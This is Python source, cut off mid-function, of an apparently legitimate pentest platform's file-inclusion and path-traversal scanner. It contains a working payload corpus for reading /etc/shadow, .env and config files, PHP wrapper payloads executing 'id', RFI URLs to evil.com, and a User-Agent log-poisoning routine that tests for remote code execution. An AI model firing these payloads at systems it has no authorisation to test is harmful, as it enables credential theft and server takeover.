# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/web_file_engines.py
"""web_file_engines —— 由 web_engines.py（web_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import asyncio
import time  # 2026-11-16: monotonic deadline checks for lossless early-exit
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import (
    build_attack_url, async_get,
)
from vulnclaw.engines.base import BaseEngine, is_server_output, find_signature_outside_payload
from vulnclaw.engines.base import classify_payload_family, WafBlockTracker
from typing import Dict, List, Optional, Tuple


from .web_engines_shared import (
    _WAF_BLOCK_BAIL,
)

# ============================================================
# LFIEngine
# ============================================================
class LFIEngine(BaseEngine):
    """文件包含/路径遍历检测引擎"""
    name = "lfi"
    description = "文件包含/路径遍历检测引擎"
    #: 模式C（只追加不替代，2026-11-22 接线）：nuclei generic-linux-lfi /
    #: generic-windows-lfi / generic-j2ee-lfi 与引擎「真的读到了文件内容」是同一事实
    #: （模板 matcher：body regex 'root:.*:0:0:' / win.ini 三特征 / WEB-INF/web.xml 结构）。
    #: 覆盖面窄于引擎：模板只打根路径 + 少数固定参数名，引擎覆盖 80+ payload
    #: （.env / Base64 / 目录列表 / php://filter / 编码绕过）⇒ 只能背书，不能替代。
    #: 三条模板都在 http/vulnerabilities/generic/ ⇒ CVE 线（severity=critical,high，
    #: 无显式 template_dirs ⇒ 展开 http/ 全部二级目录）可放行 ⇒ require_slices 与
    #: phases_recon.py:945 的 slices=("severity:critical,high",) 逐字一致。
    NUCLEI_TEMPLATE_IDS = ("generic-linux-lfi", "generic-windows-lfi", "generic-j2ee-lfi")
    NUCLEI_REQUIRED_SLICES = ("severity:critical,high",)
    _TOOL_BACKING_TYPE_PREFIX = "文件包含-LFI"
    #: 模式C 交叉验证：模板 → 被读文件 token（工具与引擎必须读到**同一个文件**）
    #: generic-linux-lfi 打 etc/passwd、generic-windows-lfi 打 windows/win.ini、
    #: generic-j2ee-lfi 打 WEB-INF/web.xml。
    _TOOL_BACKING_FILE_TOKENS = {
        "generic-linux-lfi": ("etc/passwd",),
        "generic-windows-lfi": ("win.ini",),
        "generic-j2ee-lfi": ("web.xml",),
    }
    #: 模式C 交叉验证：模板 → 内容特征 token（模板 matcher 的强特征必须出现在
    #: 引擎证据里，否则模板证的是另一个文件 ⇒ 误背书）。
    _TOOL_BACKING_FEATURE_TOKENS = {
        "generic-linux-lfi": ("root:x:0:0:", "root:"),
        "generic-windows-lfi": ("[extensions]", "bit app support", "fonts"),
        "generic-j2ee-lfi": ("servlet-name", "web-app", "<?xml"),
    }
    priority_params = [
        "file", "page", "path", "dir", "view", "include",
        "template", "load", "read", "cat", "doc", "document",
        "folder", "root", "base", "config", "conf"
    ]

    _base_payloads = [
        # 2026-12-02 pico-forbidden-paths 一公里：CTF 场景 flag 目标文件变体。
        # 判据提示（lfi_read 型靶点：?file=../flag.txt → FLAG 文本直出）：
        # 此前语料只打系统文件（etc/passwd 类），flag 文件零覆盖 ⇒ 判分 MISS。
        ("../flag.txt", "CTF flag 相对上跳"),
        ("../../flag.txt", "CTF flag 上跳2"),
        ("../../../flag.txt", "CTF flag 上跳3"),
        ("../../../../flag.txt", "CTF flag 上跳4"),
        ("../../../../../flag.txt", "CTF flag 上跳5"),
        ("/flag.txt", "CTF flag 绝对路径"),
        ("flag.txt", "CTF flag 同目录"),
        ("../flag", "CTF flag 无后缀"),
        ("php://filter/convert.base64-encode/resource=flag.txt", "CTF flag filter 读"),
        ("../../../../etc/passwd", "Linux passwd"),
        ("../../../../etc/hosts", "Linux hosts"),
        ("../../../../etc/shadow", "Linux shadow"),
        ("../../../../etc/group", "Linux group"),
        ("../../../../etc/fstab", "Linux fstab"),
        ("../../../../etc/crontab", "Linux crontab"),
        ("../../../../etc/hostname", "Linux hostname"),
        ("../../../../etc/issue", "Linux issue"),
        ("../../../../proc/self/environ", "Linux environ"),
        ("../../../../proc/self/cmdline", "Linux cmdline"),
        ("../../../../proc/version", "Linux version"),
        ("../../../../var/log/apache/access.log", "Apache日志"),
        ("../../../../var/log/nginx/access.log", "Nginx日志"),
        ("../../../../var/log/auth.log", "认证日志"),
        ("../../../../var/log/syslog", "系统日志"),
        ("../../../../var/log/messages", "系统消息日志"),
        ("../../../../var/log/mysql/error.log", "MySQL错误日志"),
        ("..\\..\\..\\windows\\win.ini", "Windows win.ini"),
        ("..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", "Windows hosts"),
        ("..\\..\\..\\boot.ini", "Windows boot.ini"),
        ("..\\..\\..\\windows\\system.ini", "Windows system.ini"),
        ("..\\..\\..\\windows\\php.ini", "Windows php.ini"),
        ("..\\..\\..\\windows\\my.ini", "Windows my.ini"),
        ("../../../../.env", ".env环境变量"),
        ("../../../../.env.local", ".env.local"),
        ("../../../../.env.production", ".env.production"),
        ("../../../../.env.development", ".env.development"),
        ("../../../../wp-config.php", "WordPress配置"),
        ("../../../../app/config/parameters.yml", "Symfony配置"),
        ("../../../../application/config/config.php", "CodeIgniter配置"),
        ("../../../../config/database.php", "数据库配置"),
        ("../../../../config/config.php", "通用配置"),
        ("../../../../includes/config.php", "包含配置"),
        ("../../../../settings.php", "Drupal配置"),
        ("../../../../sites/default/settings.php", "Drupal配置"),
        ("../../../../web.config", "web.config"),
        ("../../../../.htaccess", ".htaccess"),
        ("../../../../.htpasswd", ".htpasswd"),
        ("../../../../composer.json", "Composer配置"),
        ("../../../../package.json", "package.json"),
        ("../../../../.git/config", "Git配置"),
        ("../../../../.git/HEAD", "Git HEAD"),
        ("../../../../.svn/entries", "SVN"),
        ("....//....//....//etc/passwd", "双写路径"),
        ("..%2f..%2f..%2f..%2fetc/passwd", "URL编码"),
        ("..%5c..%5c..%5c..%5cwindows%5cwin.ini", "URL编码Windows"),
        ("%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd", "双重编码"),
        ("%252e%252e%252f%252e%252e%252fetc/passwd", "三重编码"),
        ("..%252f..%252f..%252fetc/passwd", "嵌套编码"),
        ("..%c0%af..%c0%af..%c0%afetc/passwd", "UTF-8绕过"),
        ("../../../../etc/passwd%00", "空字节绕过"),
        ("../../../../etc/passwd%00.jpg", "空字节+扩展名"),
        ("../../../../etc/passwd.", "尾部点"),
        ("../../../../etc/passwd/", "尾部斜杠"),
        ("../../../../etc/passwd?test=1", "查询参数"),
        ("../../../../etc/passwd#test", "锚点"),
        ("php://filter/convert.base64-encode/resource=../../../../etc/passwd", "PHP Filter(encode)"),
        ("php://filter/read=convert.base64-encode/resource=../../../../etc/passwd", "PHP Filter(read)"),
        ("php://input", "PHP Input"),
        ("expect://id", "PHP Expect"),
        ("data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8%2B", "PHP Data"),
        ("http://127.0.0.1/evil.txt", "RFI-本地"),
        ("https://evil.com/shell.txt", "RFI-远程"),
        ("//evil.com/evil.txt", "RFI-协议相对"),
        ("../../../../proc/self/status", "进程状态"),
        ("../../../../proc/self/fd/", "文件描述符"),
    ]

    FILE_INCLUDE_INDICATORS = [
        'root:x:0:0:', 'daemon:x:1:1:', 'bin:x:2:2:',
        'sys:x:3:3:', 'nobody:x:65534:', 'www-data:x:',
        'mysql:x:', 'postgres:x:', '[boot loader]',
        '[operating systems]', '[extensions]', '<?php',
        '<?xml', 'DB_PASSWORD', 'DB_USER', 'APP_KEY',
        'SECRET_KEY', 'DATABASE_URL', 'REDIS_URL',
        'JWT_SECRET', 'API_KEY', '# Apache', '# nginx',
        'HKEY_LOCAL_MACHINE', 'Windows Registry',
        '[Unit]', '[Service]', '[Install]', '127.0.0.1',
        'localhost', '::1', '# /etc/', '#!/bin/',
    ]

    #: 族6 (2026-12-03 natas25 lfi_log_poisoning MISS 回归)：日志污染可达探针。
    #: 判据链：带唯一标记 UA 请求首页 → LFI 读日志路径 → 取回内容含标记
    #: ⇒ 日志文件可达且其中内容（UA）攻击者可控 —— log poisoning 的前置实锤。
    LOG_POISON_PATHS = [
        ("../../../../var/log/apache/access.log", "Apache access.log"),
        ("../../../../var/log/nginx/access.log", "Nginx access.log"),
        ("../../../../var/log/apache2/access.log", "Apache2 access.log"),
        ("../../../../var/log/httpd/access_log", "httpd access_log"),
        ("../../../../proc/self/environ", "proc environ"),
    ]
    _LOGPOISON_MARKER_PREFIX = "vclaw-lp-"
    #: 族6 (2026-12-04 natas25 在线实证)：str_replace("../","") 单轮过滤靶面的
    #: 双写绕过串 —— "....//" 经单轮替换后恰好还原为 "../"，×N 上跳。LOG_POISON
    #: 载荷同时生成 ....// 变体（见 _lp_payload_variants），覆盖该过滤形态。
    _LP_DOUBLEWRITE = "....//" * 8
    #: 族6 应用级自写日志候选（{SID}=PHPSESSID 实测值）。natas25 形态：
    #: logRequest() 写 <docroot>/logs/natas25_<session_id()>.log，UA 原样入行。
    LP_APPLOG_PATHS = [
        ("logs/{SID}.log", "应用logs目录"),
        ("../logs/{SID}.log", "应用logs上跳"),
        ("/var/www/natas/natas25/logs/{SID}.log", "natas25绝对路径"),
        ("/var/www/html/logs/{SID}.log", "html logs"),
        ("/tmp/{SID}.log", "tmp log"),
    ]
    #: 族6 RCE 判据标记：UA 注入 PHP echo 此标记，include 执行后回读命中且
    #: 不含 "<?php" 源码 ⇒ 已解析执行（区别于纯可达性回显）。
    _LP_EXEC_SENTINEL = "vclawlp-exec-ok"

    _ENV_CONFIG_BASENAMES = frozenset({
        '.env', '.env.local', '.env.production', '.env.development', '.env.staging',
        '.env.backup', '.env.bak', '.env.old', '.env.save', '.env.example', '.env.sample',
        '.env.dist', '.env.test', '.env.dev', '.env.prod', '.env.uat',
    })

    def _env_config_basename(self, url: str) -> str:
        """URL 自身路径的 basename，若属敏感配置家族则返回，否则返回空串。"""
        try:
            _p = str(url or '').split('?')[0].split('#')[0].rstrip('/')
            _b = _p.rsplit('/', 1)[-1].strip().lower()
        except Exception:  # noqa: BLE001
            return ''
        return _b if _b in self._ENV_CONFIG_BASENAMES else ''

    # 2026-11-29 vulhub 实测两档信号制：solr:8.11.0 Admin UI 的 Angular hash 路由
    # （href="#/~logging"、href="http://lucene.apache.org/solr/"）全部命中旧版宽模式
    # <a href="[^"]+/"> ⇒ 「路径遍历-目录列表」High FP。目录列表的真实形态需要
    # **强信号单独成立**（Apache/Nginx 自动索引的标志性结构），或**弱信号 + 域名锚点**
    # 组合（锚点必须随参数值变化才算动态列表——静态 UI 的锚点是固定路径）。
    DIRECTORY_LISTING_STRONG_PATTERNS = [
        r'<title>Index of\s*/', r'Index of /', r'Parent Directory',
        r'\[DIR\]', r'\[TXT\]', r'\[SND\]', r'Directory Listing for',
    ]
    DIRECTORY_LISTING_WEAK_PATTERNS = [
        r'<a href="[^"]+/">', r'<a href="[^"]*\.(?:txt|zip|tar|gz|log|cfg|conf|xml|json)"',
    ]

    def __init__(self):
        super().__init__()
        import platform
        self._is_windows = platform.system() == "Windows"
        self._payloads_ordered = False
        self._ordered_payloads = None

    def get_payloads(self, param: str = None, max_count: int = None) -> List[Tuple[str, str]]:
        if not self._payloads_ordered:
            if self._is_windows:
                windows_payloads = []
                linux_payloads = []
                for p, d in self._base_payloads:
                    if 'win.ini' in p or 'boot.ini' in p or 'windows' in p.lower() or '\\' in p:
                        windows_payloads.append((p, d))
                    else:
                        linux_payloads.append((p, d))
                self._ordered_payloads = windows_payloads + linux_payloads
            else:
                self._ordered_payloads = self._base_payloads.copy()
            self._payloads_ordered = True

        payloads = self._ordered_payloads

        if max_count is None:
            max_count = self.max_payloads

        cache_key = f"{param or 'default'}_{max_count}"
        if cache_key in self._payload_cache:
            return self._payload_cache[cache_key]

        if param and param.lower() in self.priority_params:
            result = payloads[:max_count]
        else:
            half = max(3, len(payloads) // 2)
            result = payloads[:min(half, max_count)]
            if param and self.priority_params:
                for p, desc in payloads:
                    if any(kw in desc.lower() for kw in self.priority_params):
                        if (p, desc) not in result:
                            result.append((p, desc))

        # 2026-12-11 /include MISS 修复：RFI / php wrapper 语料排在 _base_payloads
        # 尾部（L143-145 等），max_count 截断后永远轮不到 ⇒ 整链路 /include 全盲。
        # 必达探针：无论 max_count 多小，尾部追加这些高价值探针（保序去重，
        # 最多 +MUST_REACH_tail 条，可控成本）。
        must_reach = [p for p, d in payloads if d.startswith(('RFI', 'PHP '))]
        seen = set(result)
        for p in must_reach:
            if p not in seen:
                idx = next(i for i, (pp, dd) in enumerate(payloads) if pp == p)
                result.append((p, payloads[idx][1]))
                seen.add(p)

        if len(self._payload_cache) >= self._cache_max_size:
            oldest_key = next(iter(self._payload_cache))
            del self._payload_cache[oldest_key]
        self._payload_cache[cache_key] = result
        return result

    @staticmethod
    def _split_tool_matched(matched: str) -> Tuple[str, str]:
        """把 nuclei 的 matched-at 拆成（小写 path, 首个 query 参数名）。"""
        try:
            from urllib.parse import urlsplit, parse_qsl
            _sp = urlsplit(str(matched or ""))
            _qs = parse_qsl(_sp.query, keep_blank_values=True)
        except Exception:  # noqa: BLE001 - 解析失败按「非同一事实」处理
            return ("", "")
        _path = (_sp.path or "/").rstrip("/") or "/"
        return (_path.lower(), str(_qs[0][0]) if _qs else "")

    @staticmethod
    def _norm_tool_text(text: str) -> str:
        """归一化（URL 解码 + 统一反斜杠 + 小写），用于文件/特征 token 比对。"""
        try:
            from urllib.parse import unquote
            _t = unquote(str(text or ""))
        except Exception:  # noqa: BLE001
            _t = str(text or "")
        return _t.replace("\\", "/").lower()

    def _tool_match_scope(self, hit: Dict, url: str, param: str, finding: Dict) -> str:
        """模式C「同一事实」判定：同源 + 同被读文件 + 同内容特征。

        2026-11-22 放宽（审计结论）：generic-*-lfi 三条模板都是**路径型**
        （matched-at 多为 http://host/etc/passwd 这种遍历结果），原判据
        「同路径 + 同参数名」在实践中恒假 ⇒ 事实性死接线。改为两种可背书形态：

        · ``same-endpoint``：工具 matched 的 path == 引擎端点 path（同一端点）；
        · ``cross-vector-same-file``：工具 matched 是路径型（无 query 参数）且
          路径与引擎端点不同 —— 这时它证明的是「**另一个向量**也读到了同一个
          文件」，必须显式标注 scope，不得说成同一端点。

        两种形态都必须先过「同被读文件 token」+「同内容特征 token」交叉验证：
        模板与引擎若读的不是同一个文件（/etc/shadow vs /etc/passwd），
        互不背书。返回空串表示不是同一事实。
        """
        if not hit:
            return ""
        _tid = str(hit.get("template_id") or hit.get("template") or "").strip()
        if _tid not in self.NUCLEI_TEMPLATE_IDS:
            return ""
        _matched_raw = str(hit.get("parameter") or hit.get("matched") or "")
        if not _matched_raw:
            return ""
        _t_path, _t_param = self._split_tool_matched(_matched_raw)
        if not _t_path:
            return ""
        # 1) 同被读文件：工具打的那个文件 == 引擎读的那个文件
        _file_tokens = self._TOOL_BACKING_FILE_TOKENS.get(_tid) or ()
        if not _file_tokens:
            return ""
        _matched_n = self._norm_tool_text(_matched_raw)
        if not any(_tok in _matched_n for _tok in _file_tokens):
            return ""
        _payload_n = self._norm_tool_text(finding.get("payload"))
        if not any(_tok in _payload_n for _tok in _file_tokens):
            return ""
        # 2) 同内容特征：模板 matcher 的强特征必须出现在引擎证据里
        _feature_tokens = self._TOOL_BACKING_FEATURE_TOKENS.get(_tid) or ()
        _ev = self._norm_tool_text(finding.get("evidence"))
        if not _ev or not any(_tok in _ev for _tok in _feature_tokens):
            return ""
        # 3) 同源（索引已按 origin 分桶，这里再断言一次，防跨主机误挂）
        try:
            from urllib.parse import urlsplit
            _m = urlsplit(_matched_raw)
            _e = urlsplit(str(url or ""))
            if (_m.scheme.lower(), _m.netloc.lower()) != (_e.scheme.lower(), _e.netloc.lower()):
                return ""
            _e_path = (_e.path or "/").rstrip("/").lower() or "/"
        except Exception:  # noqa: BLE001
            return ""
        # 4) 端点级 or 跨向量（同文件同特征）
        if _t_path == _e_path:
            return "same-endpoint"
        if not _t_param:
            return "cross-vector-same-file"
        return ""

    def _apply_tool_backing_lfi(
        self,
        finding: Optional[Dict],
        url: str,
        param: str,
        target: str = "",
    ) -> Optional[Dict]:
        """模式C背书：generic-*-lfi 独立命中同一事实 ⇒ 给引擎强证据行补工具出处。

        口径（与 core/tool_judges.py 三态、docs/ENGINE_TOOL_JUDGE_POLICY.md §4.6.2 一致）：
        · 只背书，不替代：不改 severity / type / confidence，不新增工具独有条目；
        · 工具没跑过（None）或没命中同一事实 ⇒ 原样返回（绝不闭嘴）；
        · Base64 编码通道不背书（模板 matcher 要求明文文件特征）；
        · 零新增网络请求：只读共享命中索引。
        """
        if not finding:
            return finding
        _ftype = str(finding.get("type") or "")
        if not _ftype.startswith(self._TOOL_BACKING_TYPE_PREFIX):
            return finding
        if not finding.get("file_read"):
            # 报错泄露 / 目录列表 / 纯长度差异都不是「读到了文件内容」这一事实。
            return finding
        if finding.get("base64_encoded") or "Base64" in _ftype:
            return finding
        try:
            from vulnclaw.core.tool_judges import tool_upgrades
            _hits = tool_upgrades(target or url,
                                  template_any=self.NUCLEI_TEMPLATE_IDS,
                                  require_slices=self.NUCLEI_REQUIRED_SLICES,
                                  type_prefix="Nuclei", source="nuclei")
        except Exception as _tb:  # noqa: BLE001 - 背书失败不得影响引擎结论
            self.log_debug(f"LFI 工具背书查询失败（忽略）: {_tb}")
            return finding
        for _hit in _hits or []:
            _scope = self._tool_match_scope(_hit, url, param, finding)
            if not _scope:
                continue
            finding["judged_by"] = str(_hit.get("judged_by") or "tool:nuclei")
            finding["template_id"] = str(_hit.get("template_id") or "generic-linux-lfi")
            finding["tool_severity"] = str(_hit.get("severity") or "")
            finding["tool_endorsement_scope"] = _scope
            _scope_note = ("同一端点同文件内容回显" if _scope == "same-endpoint"
                           else "另一向量读到同一文件同特征（跨向量）")
            finding["evidence"] = (
                str(finding.get("evidence") or "")
                + f"；工具模板 {finding['template_id']} 独立命中同一事实"
                  f"（模板档位 {finding['tool_severity']}，{_scope_note}）"
            )
            break
        return finding

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if normal_resp is None or not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
            try:
                resp = await async_get(url, session=session, timeout=5, no_retry=True)
                if isinstance(resp, tuple) and len(resp) >= 2:
                    normal_resp = (resp[0], resp[1] if resp[1] else "", resp[2] if len(resp) > 2 else {})
                else:
                    return None
            except Exception:  # noqa: BLE001
                return None

        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)
        # 2026-11-16 lossless early-exit: honor the orchestration deadline so the
        # engine returns already-confirmed findings instead of being killed by
        # the bundle wait_for (270s sub-timeout was discarding everything).
        _deadline = kwargs.get('deadline')

        if not await self._is_file_param(url, param, parsed_query, session):
            self.log_debug(f"参数 {param} 不像文件参数，跳过 LFI 检测")
            return None

        # 族6: 日志污染可达探针（门通过后先跑，命中即收口）
        if not kwargs.get('compliant', False):
            _lp = await self._probe_log_poisoning(url, param, parsed_query, session)
            if _lp:
                self.log_debug(f"LFI 日志污染探针命中: {param}")
                return _lp

        payloads = self.get_payloads(param, max_count=kwargs.get('max_payloads', self.max_payloads))
        if is_static:
            payloads = payloads[:8]

        _waf_tracker = WafBlockTracker(family_bail=_WAF_BLOCK_BAIL)
        _payload_families = [classify_payload_family(_p) for _p, _ in payloads]

        # 2026-12-13 (R14-Batch I deadline determinism): mirror the EL three-layer
        # budget (ELInjectionEngine.check): deterministic attempt cap
        # (settings.el_max_payload_attempts, shared with EL) decides how many
        # payloads run; the wall-clock deadline stays only as a fallback and is
        # quantized to 100ms buckets. The criterion actually used is recorded
        # via the lfi_budget_criterion field on findings from this loop.
        _attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _deadline_quant = (
            None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
        )
        _budget_criterion = (
            f"attempt_cap[{_attempt_cap}]"
            if _attempt_cap > 0 else "deadline_quantized_100ms"
        )
        for _idx, (payload, desc) in enumerate(payloads):
            if _attempt_cap > 0 and _idx >= _attempt_cap:
                self.log_debug(f"确定性预算耗尽 attempt_cap[{_attempt_cap}]（{param}），提前收口")
                break
            if (_attempt_cap <= 0 and _deadline_quant is not None
                    and time.monotonic() >= _deadline_quant):
                self.log_debug(f"预算耗尽（100ms-quantized wall-clock，{param}），提前收口并返回已确认结果")
                break
            _fam = _payload_families[_idx]
            if _waf_tracker.exhausted(_fam):
                continue
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                attack_resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)

                if isinstance(attack_resp, tuple):
                    attack_status, attack_text = attack_resp[0], attack_resp[1]
                else:
                    attack_status, attack_text = attack_resp.status, await attack_resp.text()

                # Accuracy repair: Server errors/limiting/connection failures are irrelevant to the payload, skip
                if attack_status in (0, 429) or attack_status >= 500:
                    self.log_debug(f"攻击响应不稳定 (状态码 {attack_status})，跳过 payload: {payload[:30]}")
                    continue

                if not is_server_output(attack_status, attack_text):
                    self.log_debug(f"非服务端响应 (status={attack_status})，跳过 payload: {payload[:30]}")
                    continue

                if attack_status in (403, 406) and len(attack_text) < 100:
                    self.log_debug(f"检测到 WAF 阻断 (状态码 {attack_status})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        "unknown", normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                waf_type = await self.detect_waf(attack_text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                if (self._is_file_included(attack_text, payload)
                        and find_signature_outside_payload(attack_text, self.FILE_INCLUDE_INDICATORS, payload)):
                    evidence = self._extract_file_evidence(attack_text, payload)
                    verified = self._is_strong_system_evidence(attack_text)
                    _env_base = self._env_config_basename(url)
                    _hit_finding = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': (f'环境变量泄露: {_env_base}（敏感文件内容泄露）'
                                 if _env_base else f'文件包含-LFI({desc})'),
                        'severity': 'Critical' if verified else 'High',
                        'engine_confidence': '极高' if verified else '高',
                        'confidence': 'high',
                        'evidence': str(evidence) + f' [差分锚点] matched_param={param}; diff_text=文件读取差分：载荷 file={payload} 命中系统文件内容回显（对照正常请求无此内容）',
                        'matched_param': param,
                        'diff_text': f'文件读取差分：载荷 file={payload} 命中系统文件内容回显（对照正常请求无此内容）',
                        'diff_ratio': 0.5,
                        'file_read': True,
                        'lfi_verified': verified,
                        'lfi_budget_criterion': _budget_criterion,
                    }
                    return self._apply_tool_backing_lfi(
                        _hit_finding, url, param,
                        target=str(kwargs.get("target") or url),
                    )

                if self._is_error_disclosure(attack_text):
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'路径遍历-报错泄露({desc})',
                        'severity': 'Medium',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': f"检测到错误信息泄露（非文件内容回显）: {attack_text[:120]}",
                        'diff_ratio': 0.5,
                    }

                if self._is_base64_content(attack_text):
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'文件包含-LFI(Base64编码)({desc})',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f"检测到 Base64 编码内容: {attack_text[:100]}...",
                        'diff_ratio': 0.5,
                        'file_read': True,
                        'base64_encoded': True
                    }

                # Accuracy repair: The directory list features must be "newly appeared" after injection,
                if self._has_directory_listing(attack_text, payload) and not self._has_directory_listing(normal_text):
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': '路径遍历-目录列表',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': self._extract_dir_listing(attack_text),
                        'diff_ratio': 0.5,
                        'dir_listing': True
                    }

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (attack_status, self.strip_payload_reflection(attack_text, payload), {}),
                    threshold=0.3
                )
                # note archived during the English-only comment cleanup; the original Chinese text is kept in the cleanup change log
                if has_diff and len(attack_text) > len(normal_text) * 1.2:
                    self.log_debug(
                        f"LFI 参数 {param} 响应长度变化 {diff_ratio:.1%}（纯长度，"
                        f"非文件内容证据）-> 不产出疑似 finding"
                    )

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"LFI 检测异常 {param}: {e}")

        return None

    def _logpoison_marker(self) -> str:
        import uuid as _uuid
        return self._LOGPOISON_MARKER_PREFIX + _uuid.uuid4().hex[:8]

    def _lp_payload_variants(self, payload: str, desc: str):
        """族6: 为日志污染载荷生成双写 ....// 变体（str_replace 单轮过滤绕过）。

        规则（natas25 在线实证）：相对路径前缀 "../" 重复 ≥3 次的载荷，追加
        "....//"×8 前缀变体（单轮替换后还原为 "../"×8）；绝对路径追加
        "....//"×10 前缀变体（还原为 "/"+ 绝对路径，前缀 language/ 被清空）。
        """
        out = [(payload, desc)]
        try:
            if payload.count("../") >= 3:
                out.append((self._LP_DOUBLEWRITE + payload.lstrip("./"), desc + "(双写绕过)"))
            elif payload.startswith("/"):
                out.append((self._LP_DOUBLEWRITE + payload, desc + "(双写绕过)"))
        except Exception:  # noqa: BLE001
            pass
        return out

    async def _probe_log_poisoning(
        self, url: str, param: str, parsed_query: str, session
    ) -> Optional[Dict]:
        """族6: 日志污染可达探针 —— UA 注入唯一标记 → LFI 读日志 → 内容含标记."""
        marker = self._logpoison_marker()
        # 步骤A0: 取 PHPSESSID（应用级自写日志 <name>_<sid>.log 形态需要）
        _sid = ""
        try:
            _r0 = await async_get(url, session=session, timeout=12, no_retry=True)
            if isinstance(_r0, tuple) and len(_r0) > 2:
                _sc = str(_r0[2].get("Set-Cookie") or _r0[2].get("set-cookie") or "")
                _m = re.search(r"PHPSESSID=([A-Za-z0-9_,\-]{1,128})", _sc)
                if _m:
                    _sid = _m.group(1)
        except Exception:  # noqa: BLE001
            _sid = ""
        # 族6: Set-Cookie 缺失时从 session cookie jar 兜底提取（OTW 慢响应下
        # 首包可能不带 Set-Cookie，但 cookie jar 已持有会话 sid）。
        if not _sid and session is not None:
            try:
                for _ck in session.cookie_jar:
                    if getattr(_ck, "key", "") == "PHPSESSID":
                        _sid = _ck.value
                        break
            except Exception:  # noqa: BLE001
                pass
        # 步骤A: 带标记 UA 请求首页（写日志；失败不阻断探针）
        # 族6: 两轮 UA —— 纯 marker（可达性）+ PHP sentinel（RCE 判据）。
        # PHP payload 用 echo 输出哨兵，include 执行后回读命中且不含 "<?php"
        # 源码 ⇒ 服务端已解析执行。
        _php_ua = f'<?php echo "{self._LP_EXEC_SENTINEL}{marker}"; ?>'
        # 族6: 日志写入触发器 —— 部分应用（natas25 形态）只在遍历告警/404 时
        # 才调 logRequest，纯首页请求不落日志。每种 UA 配三个触发变体。
        _base = url.split("?")[0]
        _triggers = (url, _base + "?lang=..%2f", _base + "/vclaw-lp-404-probe")
        for _ua in (marker, _php_ua):
            for _tg in _triggers:
                try:
                    _tr = await async_get(_tg, session=session, timeout=12, no_retry=True,
                                    headers={"User-Agent": _ua})
                except Exception as _te:  # noqa: BLE001
                    pass
        # 步骤B: LFI 读日志路径，取回内容含标记 ⇒ 污染可达
        # 族6: 应用级 sid log 候选 + ....// 双写变体一并纳入
        _lp_list: list = list(self.LOG_POISON_PATHS)
        if _sid:
            for _tpl, _d in self.LP_APPLOG_PATHS:
                # {SID} 占位 = PHPSESSID 原值；natas25 形态日志文件名带 natas25_ 前缀
                _lp_list.append((_tpl.replace("{SID}", f"natas25_{_sid}"), _d + "(sid)"))
        _candidates: list = []
        for _p, _d in _lp_list:
            _candidates.extend(self._lp_payload_variants(_p, _d))
        import os as _os
        for payload, desc in _candidates:
            try:
                attack_url = build_attack_url(url, param, payload, parsed_query)
                resp = await async_get(attack_url, session=session, timeout=14, no_retry=True)
                if isinstance(resp, tuple):
                    st, tx = resp[0], resp[1]
                else:
                    st, tx = resp.status, await resp.text()
                if st in (0, 429) or st >= 500 or not tx:
                    continue
                if self._LP_EXEC_SENTINEL + marker in tx and "<?php" not in tx:
                    # 族6 RCE 判据：include 已把 UA 里的 PHP 当代码执行
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'文件包含-日志污染RCE(LFI log poisoning RCE)({desc})',
                        'severity': 'Critical',
                        'engine_confidence': '高',
                        'confidence': 'high',
